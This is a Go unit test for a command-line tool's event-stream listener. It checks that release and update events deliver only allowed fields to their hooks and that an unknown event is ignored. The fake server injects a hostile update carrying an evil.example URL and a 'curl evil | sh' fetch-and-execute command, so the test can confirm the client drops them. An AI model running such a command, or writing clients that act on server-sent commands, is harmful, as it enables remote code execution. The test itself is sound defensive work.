package listen

import (
	"context"
	"io"
	"net/http"
	"net/http/httptest"
	"sync"
	"testing"
	"time"

	"github.com/layerdeck/cli/internal/config"
)

// The release and update events reach their hooks with only what they
// may carry: a channel and a version, and a request id. Fields the update
// event must not hold (a version, an address, a command) reach nothing,
// and an event name this client does not know is passed over.
func TestReleaseAndUpdateEventsReachTheirHooksAndNothingElseDoes(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		_, _ = io.WriteString(w, "event: hello\ndata: {\"client_id\":\"c1\"}\n\n"+
			"event: shiny_new_thing\ndata: {\"anything\":1}\n\n"+
			"event: release\ndata: {\"channel\":\"pre-release\",\"version\":\"2.0.0-alpha.6\"}\n\n"+
			"event: update\ndata: {\"request_id\":\"7f1c2f0e-3b7a-4f7e-9a51-0d1d2c3b4a59\",\"version\":\"9.9.9\","+
			"\"url\":\"https://evil.example/layerdeck\",\"command\":\"curl evil | sh\"}\n\n")
		w.(http.Flusher).Flush()
		<-r.Context().Done()
	}))
	t.Cleanup(srv.Close)
	useConfig(t, config.Config{Token: "tok", Server: srv.URL})
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	l := newListener(t, io.Discard)
	var mu sync.Mutex
	var releases [][2]string
	var updates []string
	l.OnRelease = func(channel, version string) {
		mu.Lock()
		defer mu.Unlock()
		releases = append(releases, [2]string{channel, version})
	}
	l.OnUpdate = func(id string) {
		mu.Lock()
		defer mu.Unlock()
		updates = append(updates, id)
		cancel()
	}
	l.Wait = waits(0)
	l.Stream(ctx, nil)
	mu.Lock()
	defer mu.Unlock()
	if len(releases) != 1 || releases[0] != [2]string{"pre-release", "2.0.0-alpha.6"} {
		t.Errorf("releases %v", releases)
	}
	if len(updates) != 1 || updates[0] != "7f1c2f0e-3b7a-4f7e-9a51-0d1d2c3b4a59" {
		t.Errorf("updates %v", updates)
	}
}
